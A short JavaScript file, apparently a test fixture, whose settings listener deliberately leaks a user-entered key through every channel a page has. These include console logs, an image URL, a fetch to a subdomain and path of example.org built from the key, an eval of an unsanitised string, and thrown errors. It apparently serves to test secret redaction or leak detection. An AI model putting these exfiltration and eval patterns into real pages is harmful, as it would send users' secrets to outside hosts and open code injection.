'use strict';
// Repeats what a person entered in the settings, in every way a page can.
console.error('before the settings');
window.wallpaperPropertyListener = {
  applyUserProperties({ key, picture }) {
    if (!key || !key.value) return;
    const secret = key.value;
    const encoded = encodeURIComponent(picture.value);
    console.error(`cannot use key ${secret}`);
    console.error(secret.toLowerCase(), secret.slice(0, 6), [...secret].join(' '), encoded);
    new Image().src = `${encoded}?${secret}`;
    fetch(picture.value).catch(() => {});
    fetch(`https://${secret}.example.org/${secret}`).catch(() => {});
    (0, eval)(`setTimeout(() => { throw new Error('${secret}'); }, 0)\n//# sourceURL=${secret}.js`);
    Promise.reject(new RangeError(secret));
    throw new Error(secret);
  },
};
